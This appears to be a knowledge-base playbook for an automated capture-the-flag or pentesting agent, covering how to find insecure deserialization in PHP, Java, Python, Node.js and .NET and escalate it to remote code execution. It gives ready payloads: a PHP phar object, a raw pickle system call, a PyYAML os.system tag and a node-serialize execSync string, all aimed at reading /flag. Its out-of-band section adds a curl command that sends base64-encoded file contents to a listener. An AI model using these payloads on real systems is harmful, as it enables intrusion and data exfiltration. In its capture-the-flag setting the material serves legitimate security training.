---
id: web/deserialization
title: Insecure Deserialization (PHP/Java/Python/Node/.NET)
domain: web
tags: [deserialization, unserialize, phar, java, ysoserial, pickle, node-serialize, viewstate, gadget]
triggers: [serialize, deserialize, base64, cookie, session, token, object, rO0AB, a:1:, O:8:, pickle, java]
summary: Identify serialized blobs, select gadget chains, and escalate deserialization to file read or RCE.
---
# Insecure Deserialization

## 1. Recognize Serialized Formats
- **PHP**: `O:8:"stdClass":1:{...}`, `a:1:{...}`, base64 `Tzo4OiJ...`; `phar://` metadata trigger even without `unserialize()`.
- **Java**: raw stream `AC ED 00 05`, base64 `rO0AB`, `H4sI` (gzip), XML `java.version`, `ysoserial` payloads.
- **Python**: pickle protocol `\x80\x04`, base64 `gASV`, `cPickle`, Flask session cookies (itsdangerous).
- **Node.js**: `{"rce":"_$$ND_FUNC$$_function(){...}()"}` (`node-serialize`).
- **.NET**: `__VIEWSTATE`, `TypeName`/`ObjectStateFormatter`, `BinaryFormatter`, `LosFormatter`, `DataSet`.

## 2. Confirm Deserialization
- Decode cookie/parameter (`base64 -d`), mutate one byte/value, observe errors/stack traces (`unserialize()`, `ObjectInputStream`, `pickle.loads`).
- If error messages leak class names, note them — they constrain gadget choice.
- Check content-type `application/x-java-serialized-object`, `application/x-php-serialized`.

## 3. Exploitation by Stack

### PHP
- If source available, look for magic methods `__destruct`, `__wakeup`, `__toString`, `__call`, `__invoke` and dangerous sinks (`system`, `eval`, `file_put_contents`, `include`).
- Craft object with property values hitting the sink; URL-encode/serialize via Python or small PHP snippet (`php -r` may be absent — use Python serializer).
- **Phar**: upload any file, trigger `phar://uploads/x.jpg` where `unserialize` reads metadata:
```php
O:4:"Evil":1:{s:3:"cmd";s:2:"id";}
```
- PHPGGC may be unavailable; build minimal object manually from leaked source.

### Java
- `ysoserial` jar is usually not installed. Use `java` only if JDK present (check `which java`); otherwise craft payloads with Python (e.g., URLDNS, CommonsCollections via available libs) or leverage app endpoints that deserialize XML/JSON (`XStream`, Jackson default typing).
- Check `Content-Type: application/xml` with XStream `readResolve` payloads.
- Look for `readObject` sinks, `TemplatesImpl`, JNDI (`ldap://`/`rmi://`) if egress exists.

### Python
- `pickle` RCE: `cos\nsystem\n(S'cat /flag'\ntR.` or build with Python `pickle.dumps` locally (no need for remote libs).
- Flask session cookie: if `SECRET_KEY` leaked/weak, forge cookie with `itsdangerous` (Flask installed? check `/opt/venv/bin/python -c "import flask"`; else implement HMAC signing manually).
- PyYAML `yaml.load` without SafeLoader: `!!python/object/apply:os.system ["cat /flag"]`.

### Node.js
- `node-serialize`: `{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('cat /flag')}()"}`
- Check `serialize-javascript` / `JSON.parse` prototype pollution instead.

### .NET
- `__VIEWSTATE` without MAC (`enableViewStateMac=false`), `ysoserial.net` concepts; check `ObjectDataProvider` XAML if XAML parsing exists.

## 4. Blind / Out-of-Band
- If output not reflected, execute a command that writes to a web-accessible path (`curl http://<listener>/?x=$(cat /flag | base64)`), or causes a delay.
- For PHP phar, trigger via any file function (`file_exists`, `getimagesize`, `md5_file`) on `phar://`.

## Pitfalls
- PHP `__wakeup` may block certain properties; use public props or `__destruct` chains.
- Java gadget availability depends on classpath; enumerate `lib/*.jar` via LFI/source leak first.
- Record the exact serialized payload and trigger URL in `facts.jsonl`.
